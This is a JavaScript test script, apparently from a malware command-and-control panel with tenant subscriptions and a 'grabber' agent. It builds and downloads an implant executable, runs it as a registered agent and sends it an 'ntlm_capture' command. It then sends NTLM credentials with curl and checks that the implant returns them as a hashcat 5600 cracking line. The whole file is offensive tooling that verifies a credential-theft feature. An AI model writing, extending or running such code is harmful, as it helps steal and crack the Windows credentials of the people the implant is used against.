// language: JavaScript (ESM), file: painel/tools/test-ntlm.mjs
// Servidor de captura NTLM no agente + cliente curl (NTLM) -> linha hashcat.

import { spawn, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8840 + Math.floor(Math.random() * 9);
const CAPTURA = 8890 + Math.floor(Math.random() * 9);
const TOKEN = 'nt' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-nt-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'NTLM', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const pedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'ntlm_capture', payload: { port: CAPTURA, timeout_ms: 25000 } }),
    });
    const rid = pedido.corpo && pedido.corpo.request_id;
    await esperar(1500);
    const curl = spawnSync('C:\\Windows\\System32\\curl.exe',
      ['--ntlm', '-u', 'alice:segredo123', '--max-time', '10',
       `http://127.0.0.1:${CAPTURA}/`], { encoding: 'utf8', timeout: 15000 });
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('captura respondeu', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 140) : 'sem resposta');
    check('usuario capturado', Boolean(resultado && resultado.user === 'alice'), resultado ? resultado.user : '');
    check('linha hashcat 5600', Boolean(resultado && typeof resultado.hashcat === 'string' &&
      resultado.hashcat.startsWith('alice::') && resultado.hashcat.split(':').length >= 5),
      resultado ? JSON.stringify(resultado).slice(0, 180) : '');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
